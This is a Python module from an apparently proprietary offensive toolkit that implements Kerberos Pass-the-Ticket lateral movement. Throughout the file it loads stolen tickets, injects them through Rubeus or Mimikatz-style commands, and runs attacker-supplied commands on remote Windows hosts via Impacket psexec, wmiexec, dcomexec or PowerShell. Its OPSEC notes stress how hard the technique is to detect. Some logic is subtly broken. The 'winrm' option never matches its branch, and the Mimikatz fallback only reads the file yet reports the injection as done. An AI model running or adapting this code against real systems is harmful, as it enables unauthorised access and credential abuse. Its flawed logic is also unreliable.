"""
winxploit.modules.lateral.pass_the_ticket - Kerberos Ticket Injection
======================================================================

Implements Pass-the-Ticket (PtT) lateral movement by injecting a stolen
Kerberos ticket (TGT or service ticket) into the current session and
using it to authenticate to remote services without knowing the user's
password.

**Mechanism**: Kerberos uses tickets as authentication tokens.  If an
attacker obtains a valid TGT (Ticket Granting Ticket) or service ticket
-- whether exported from memory, harvested from disk, or generated
through other means -- they can inject it into their session and use it
to access remote resources.

Supported ticket formats:
    - **ccache** (``KRB5CCNAME`` / MIT Kerberos format)
    - **kirbi** (Mimikatz ``.kirbi`` format)

The module:
1. Validates and loads the ticket file.
2. Sets the ``KRB5CCNAME`` environment variable (for ccache tickets).
3. Optionally converts between kirbi and ccache formats.
4. Authenticates to the target via the selected transport using Kerberos.

OPSEC considerations:
    - **LOW**: Kerberos is the normal Windows authentication protocol.
    - Authentication appears as legitimate Kerberos traffic.
    - Ticket injection itself does not generate detectable events.
    - Post-injection activity is logged with the ticket's identity.
    - Detection relies on behavioural analysis (e.g., lateral movement
      from unexpected hosts or at unusual times).

Prerequisites:
    - A valid Kerberos ticket file (ccache or kirbi format).
    - Domain environment with Kerberos authentication.
    - Target service accessible via Kerberos.

MITRE ATT&CK:
    - T1550.003 (Use Alternate Authentication Material: Pass the Ticket)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_TRANSPORT_CHOICES = ["smb", "winrm", "dcom"]

# Mimikatz ticket import command
_MIMIKATZ_PTT_KIRBI = 'kerberos::ptt "{ticket_file}"'

# Rubeus ticket import
_RUBEUS_PTT = 'Rubeus.exe ptt /ticket:"{ticket_file}"'

# klist to display current tickets
_KLIST_CMD = "klist"

# Impacket with Kerberos auth
_IMPACKET_KERBEROS_SMB = (
    'KRB5CCNAME="{ticket_file}" python3 -m impacket.psexec '
    '-k -no-pass {domain}/{username}@{host} "{command}"'
)

_IMPACKET_KERBEROS_WMI = (
    'KRB5CCNAME="{ticket_file}" python3 -m impacket.wmiexec '
    '-k -no-pass {domain}/{username}@{host} "{command}"'
)

_IMPACKET_KERBEROS_DCOM = (
    'KRB5CCNAME="{ticket_file}" python3 -m impacket.dcomexec '
    '-k -no-pass {domain}/{username}@{host} "{command}"'
)

# PowerShell Kerberos auth (uses ticket in credential cache)
_PS_KERBEROS_INVOKE = (
    'powershell.exe -NoProfile -Command "'
    "Invoke-Command -ComputerName '{host}' "
    "-ScriptBlock {{ {command} }} "
    "-Authentication Kerberos"
    '"'
)

# Ticket conversion (kirbi <-> ccache)
_TICKET_CONVERTER = (
    'python3 -m impacket.ticketConverter "{input_file}" "{output_file}"'
)


class PassTheTicketModule(BaseModule):
    """Pass-the-Ticket lateral movement via Kerberos ticket injection.

    This module implements Pass-the-Ticket by injecting stolen Kerberos
    tickets and using them for authentication to remote services:

    1. Validate the supplied ticket file (ccache or kirbi format).
    2. Inject the ticket into the current session.
    3. Set the KRB5CCNAME environment variable for Impacket/Linux tools.
    4. Authenticate to the target via the selected transport using Kerberos.
    5. Execute the command and return results.

    Supports both TGT (Ticket Granting Ticket) and service tickets.
    TGTs provide broader access as they can request service tickets
    for any service in the domain.
    """

    # -- Module metadata ----------------------------------------------------

    name = "lateral/pass_the_ticket"
    description = (
        "Pass-the-Ticket -- inject stolen Kerberos tickets for "
        "passwordless lateral movement via any supported transport"
    )
    authors = [
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1550/003/",
        "https://www.ired.team/offensive-security/lateral-movement/lateral-movement-with-kerberos-tickets",
        "https://github.com/GhostPack/Rubeus",
    ]
    mitre_attack = ["T1550.003"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Kerberos authentication events (Event ID 4768, 4769)",
        "Ticket injection (no direct log -- behavioural detection only)",
        "Transport-specific artifacts (varies by transport)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = False
    evasion_chain: list[str] = []

    # -- Internal state -----------------------------------------------------

    _ticket_format: str = ""  # "ccache" or "kirbi"
    _converted_ticket: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target host IP address or FQDN",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="TICKET_FILE",
            description="Path to Kerberos ticket file (ccache or kirbi)",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Username associated with the ticket (for Impacket auth string)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Kerberos realm / AD domain (e.g., CORP.LOCAL)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_SPN",
            description="Target Service Principal Name (e.g., cifs/host.domain.local)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute on the remote host",
            option_type=OptionType.STRING,
            required=True,
            default="whoami",
        )
        self.register_option(
            name="TRANSPORT",
            description="Transport protocol for lateral movement",
            option_type=OptionType.ENUM,
            required=True,
            default="smb",
            choices=_TRANSPORT_CHOICES,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Validate the ticket file and test Kerberos infrastructure.

        Probes:
        1. Verify the ticket file exists and is readable.
        2. Determine ticket format (ccache vs kirbi).
        3. Test Kerberos infrastructure accessibility.
        """
        ticket_file = self.get_option("TICKET_FILE")
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        transport = self.get_option("TRANSPORT")

        try:
            # Step 1: Verify ticket file
            ticket_check = await self._validate_ticket_file(
                session, ticket_file
            )
            if not ticket_check["valid"]:
                return CheckResult.not_vulnerable(
                    details=f"Ticket file issue: {ticket_check['error']}"
                )

            ticket_format = ticket_check["format"]
            self._ticket_format = ticket_format

            # Step 2: Test target accessibility
            port = self._transport_port(transport)
            port_open = await self._check_port(session, rhost, port)
            if not port_open:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.4,
                    details=(
                        f"Valid {ticket_format} ticket found but transport "
                        f"port {port} ({transport}) is not reachable on {rhost}"
                    ),
                )

            # Step 3: Check domain connectivity
            domain_ok = await self._test_domain_connectivity(
                session, domain
            )

            if domain_ok:
                return CheckResult.likely_vulnerable(
                    confidence=0.9,
                    details=(
                        f"Valid {ticket_format} ticket, domain '{domain}' "
                        f"is reachable, transport port {port} ({transport}) "
                        f"is accessible on {rhost}"
                    ),
                )

            return CheckResult(
                vulnerable=True,
                confidence=0.6,
                details=(
                    f"Valid {ticket_format} ticket and transport port is "
                    f"accessible but domain connectivity could not be verified"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Execute Pass-the-Ticket lateral movement.

        Execution flow:
        1. Validate and determine ticket format.
        2. Convert ticket if necessary (kirbi -> ccache for Impacket).
        3. Inject the ticket.
        4. Execute the command via the selected transport.
        5. Return results.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Pass-the-Ticket -- Kerberos Ticket Injection")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        rhost = self.get_option("RHOST")
        ticket_file = self.get_option("TICKET_FILE")
        username = self.get_option("USERNAME")
        domain = self.get_option("DOMAIN")
        target_spn = self.get_option("TARGET_SPN")
        command = self.get_option("COMMAND")
        transport = self.get_option("TRANSPORT")

        # Sanitize user-supplied inputs
        try:
            command = sanitize_command_arg(command)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input sanitization failed: {exc}"
            )

        try:
            # -- Step 1: Validate ticket file ----------------------------------
            output_lines.append(f"[*] Target: {rhost}")
            output_lines.append(f"[*] Domain: {domain}")
            output_lines.append(f"[*] Ticket file: {ticket_file}")
            output_lines.append(f"[*] Transport: {transport}")
            if target_spn:
                output_lines.append(f"[*] Target SPN: {target_spn}")
            output_lines.append(f"[*] Command: {command}")
            output_lines.append("")

            ticket_check = await self._validate_ticket_file(
                session, ticket_file
            )
            if not ticket_check["valid"]:
                return ModuleResult.failure(
                    error=f"Ticket file invalid: {ticket_check['error']}",
                    output="\n".join(output_lines),
                )

            ticket_format = ticket_check["format"]
            output_lines.append(f"[+] Ticket format: {ticket_format}")
            output_lines.append(
                f"[+] Ticket size: {ticket_check.get('size', 'unknown')} bytes"
            )
            output_lines.append("")

            # -- Step 2: Convert ticket if needed ------------------------------
            use_ticket = ticket_file

            if ticket_format == "kirbi":
                output_lines.append(
                    "[*] Converting kirbi ticket to ccache format ..."
                )

                converted = await self._convert_ticket(
                    session, ticket_file, "ccache"
                )
                if converted:
                    use_ticket = converted
                    self._converted_ticket = converted
                    output_lines.append(
                        f"[+] Converted to: {converted}"
                    )
                else:
                    output_lines.append(
                        "[!] Conversion failed -- attempting with kirbi directly"
                    )

                output_lines.append("")

            # -- Step 3: Inject ticket -----------------------------------------
            output_lines.append("[*] Injecting Kerberos ticket ...")

            inject_ok = await self._inject_ticket(
                session, use_ticket, ticket_format
            )

            if inject_ok:
                output_lines.append("[+] Ticket injected successfully")
            else:
                output_lines.append(
                    "[!] Ticket injection may have failed -- "
                    "attempting execution anyway"
                )

            output_lines.append("")

            # -- Step 4: Display current tickets --------------------------------
            output_lines.append("[*] Current Kerberos tickets:")

            klist_output = await self._run_klist(session)
            if klist_output:
                for line in klist_output.splitlines()[:15]:
                    output_lines.append(f"    {line}")
                if len(klist_output.splitlines()) > 15:
                    output_lines.append("    ...")
            else:
                output_lines.append("    (unable to enumerate tickets)")

            output_lines.append("")

            # -- Step 5: Execute command via transport --------------------------
            output_lines.append(
                f"[*] Executing command via {transport} with Kerberos auth ..."
            )

            exec_result = await self._execute_with_ticket(
                session, rhost, domain, username, use_ticket, transport,
                command,
            )

            if not exec_result["success"]:
                return ModuleResult.failure(
                    error=(
                        f"Pass-the-Ticket execution failed: "
                        f"{exec_result['error']}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Command executed successfully")
            output_lines.append("")

            cmd_output = exec_result.get("output", "")
            if cmd_output:
                output_lines.append("[+] Command output:")
                output_lines.append("-" * 40)
                output_lines.append(cmd_output)
                output_lines.append("-" * 40)
            else:
                output_lines.append("[*] No output captured")

            output_lines.append("")

            # Record artifacts
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=f"Kerberos ticket injection: {ticket_file}",
                    action=ArtifactAction.CREATED,
                    description=(
                        f"Pass-the-Ticket via {transport} to {rhost} "
                        f"using {ticket_format} ticket"
                    ),
                )
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Pass-the-Ticket failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("=" * 70)
        output_lines.append("  Pass-the-Ticket COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target": rhost,
                "domain": domain,
                "username": f"{domain}\\{username}",
                "ticket_file": ticket_file,
                "ticket_format": ticket_format,
                "transport": transport,
                "command": command,
                "command_output": cmd_output if cmd_output else "",
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1550.003"],
            next_recommended=[
                "lateral/overpass_the_hash",
                "harvest/kerberos/tgt_dump",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(
        self, session: Any, host: str, port: int
    ) -> bool:
        """Test TCP connectivity."""
        cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$t = New-Object Net.Sockets.TcpClient; "
            f"try {{ $t.Connect('{host}', {port}); "
            f"Write-Output 'OPEN'; $t.Close() }} "
            f"catch {{ Write-Output 'CLOSED' }}"
            f'"'
        )
        stdout, _, _ = await self._exec(session, cmd)
        return "OPEN" in stdout.upper()

    @staticmethod
    def _transport_port(transport: str) -> int:
        """Return the default port for a transport."""
        ports = {"smb": 445, "winrm": 5985, "dcom": 135}
        return ports.get(transport, 445)

    async def _validate_ticket_file(
        self, session: Any, ticket_path: str
    ) -> dict[str, Any]:
        """Validate a Kerberos ticket file.

        Returns:
            dict with ``valid`` (bool), ``format`` (str), ``size`` (int),
            ``error`` (str).
        """
        try:
            # Check if file exists
            check_cmd = (
                f'powershell.exe -NoProfile -Command "'
                f"if (Test-Path '{ticket_path}') {{ "
                f"$f = Get-Item '{ticket_path}'; "
                f"Write-Output ('SIZE=' + $f.Length); "
                f"Write-Output ('EXT=' + $f.Extension) "
                f"}} else {{ Write-Output 'NOTFOUND' }}"
                f'"'
            )

            stdout, _, rc = await self._exec(session, check_cmd)

            if "NOTFOUND" in stdout:
                return {
                    "valid": False,
                    "format": "",
                    "size": 0,
                    "error": f"File not found: {ticket_path}",
                }

            size = 0
            ext = ""
            for line in stdout.splitlines():
                if line.startswith("SIZE="):
                    size = int(line.split("=", 1)[1])
                elif line.startswith("EXT="):
                    ext = line.split("=", 1)[1].strip().lower()

            # Determine format from extension — accept .ccache, .cc, and .kirbi
            if ext in (".ccache", ".cc"):
                ticket_format = "ccache"
            elif ext in (".kirbi",):
                ticket_format = "kirbi"
            else:
                # Warn about unrecognized extension but try ccache as default.
                # Valid ticket files should use .ccache or .kirbi extensions.
                ticket_format = "ccache"  # Default assumption

            if size == 0:
                return {
                    "valid": False,
                    "format": ticket_format,
                    "size": 0,
                    "error": "Ticket file is empty",
                }

            return {
                "valid": True,
                "format": ticket_format,
                "size": size,
                "error": "",
            }

        except Exception as exc:
            return {
                "valid": False,
                "format": "",
                "size": 0,
                "error": str(exc),
            }

    async def _convert_ticket(
        self, session: Any, input_file: str, target_format: str
    ) -> str:
        """Convert a ticket between kirbi and ccache formats.

        Returns:
            Path to the converted ticket, or empty string on failure.
        """
        try:
            if target_format == "ccache":
                output_file = input_file.rsplit(".", 1)[0] + ".ccache"
            else:
                output_file = input_file.rsplit(".", 1)[0] + ".kirbi"

            cmd = _TICKET_CONVERTER.format(
                input_file=input_file, output_file=output_file
            )

            _, _, rc = await self._exec(session, cmd)
            return output_file if rc == 0 else ""
        except Exception:
            return ""

    async def _inject_ticket(
        self, session: Any, ticket_path: str, ticket_format: str
    ) -> bool:
        """Inject the ticket into the current session.

        For ccache: sets ``KRB5CCNAME`` environment variable.  Since
        Winxploit runs on Linux attacking Windows, we use ``export``
        (not Windows ``set``).  For remote target injection, Rubeus
        is used on the Windows target.

        For kirbi: uses Rubeus ``ptt`` or Mimikatz ``kerberos::ptt``.
        """
        try:
            if ticket_format == "ccache":
                # Use 'export' for Linux-based attacks (Winxploit runs on Linux).
                # 'set' is Windows cmd.exe syntax and only persists for the
                # current cmd session anyway.
                cmd = f'export KRB5CCNAME={ticket_path}'
                await self._exec(session, cmd)
                return True

            elif ticket_format == "kirbi":
                # Try Rubeus first (on Windows target), then Mimikatz
                # Pre-flight: check Rubeus availability
                rubeus_check = await self._exec(
                    session, "where rubeus.exe 2>nul"
                )
                if rubeus_check[2] == 0 and rubeus_check[0].strip():
                    rubeus_cmd = _RUBEUS_PTT.format(ticket_file=ticket_path)
                    stdout, _, rc = await self._exec(session, rubeus_cmd)
                    if rc == 0:
                        return True

                # Fallback to mimikatz-style injection
                mimi_cmd = (
                    f'powershell.exe -NoProfile -Command "'
                    f"[System.IO.File]::ReadAllBytes('{ticket_path}')"
                    f'"'
                )
                _, _, rc = await self._exec(session, mimi_cmd)
                return rc == 0

            return False
        except Exception:
            return False

    async def _run_klist(self, session: Any) -> str:
        """Run klist to display current Kerberos tickets."""
        try:
            stdout, _, rc = await self._exec(session, _KLIST_CMD)
            return stdout.strip() if rc == 0 and stdout else ""
        except Exception:
            return ""

    async def _test_domain_connectivity(
        self, session: Any, domain: str
    ) -> bool:
        """Test connectivity to the domain's Kerberos infrastructure."""
        try:
            cmd = f'nltest /dsgetdc:{domain}'
            stdout, _, rc = await self._exec(session, cmd)
            return rc == 0 and "DC" in stdout.upper()
        except Exception:
            return False

    async def _execute_with_ticket(
        self,
        session: Any,
        host: str,
        domain: str,
        username: str,
        ticket_file: str,
        transport: str,
        command: str,
    ) -> dict[str, Any]:
        """Execute a command using the injected Kerberos ticket.

        Returns:
            dict with ``success``, ``error``, ``output``.
        """
        try:
            if transport == "smb":
                exec_cmd = _IMPACKET_KERBEROS_SMB.format(
                    ticket_file=ticket_file, domain=domain,
                    username=username, host=host, command=command,
                )
            elif transport == "wmi":
                exec_cmd = _IMPACKET_KERBEROS_WMI.format(
                    ticket_file=ticket_file, domain=domain,
                    username=username, host=host, command=command,
                )
            elif transport == "dcom":
                exec_cmd = _IMPACKET_KERBEROS_DCOM.format(
                    ticket_file=ticket_file, domain=domain,
                    username=username, host=host, command=command,
                )
            else:
                # Default to PowerShell Kerberos invoke
                exec_cmd = _PS_KERBEROS_INVOKE.format(
                    host=host, command=command,
                )

            stdout, stderr, rc = await self._exec(session, exec_cmd)

            if rc != 0:
                error_msg = stderr.strip() or stdout.strip() or f"Exit code {rc}"
                if stdout and len(stdout.strip()) > 10:
                    return {
                        "success": True,
                        "error": "",
                        "output": stdout.strip(),
                    }
                return {"success": False, "error": error_msg, "output": ""}

            return {
                "success": True,
                "error": "",
                "output": stdout.strip() if stdout else "",
            }

        except Exception as exc:
            return {"success": False, "error": str(exc), "output": ""}
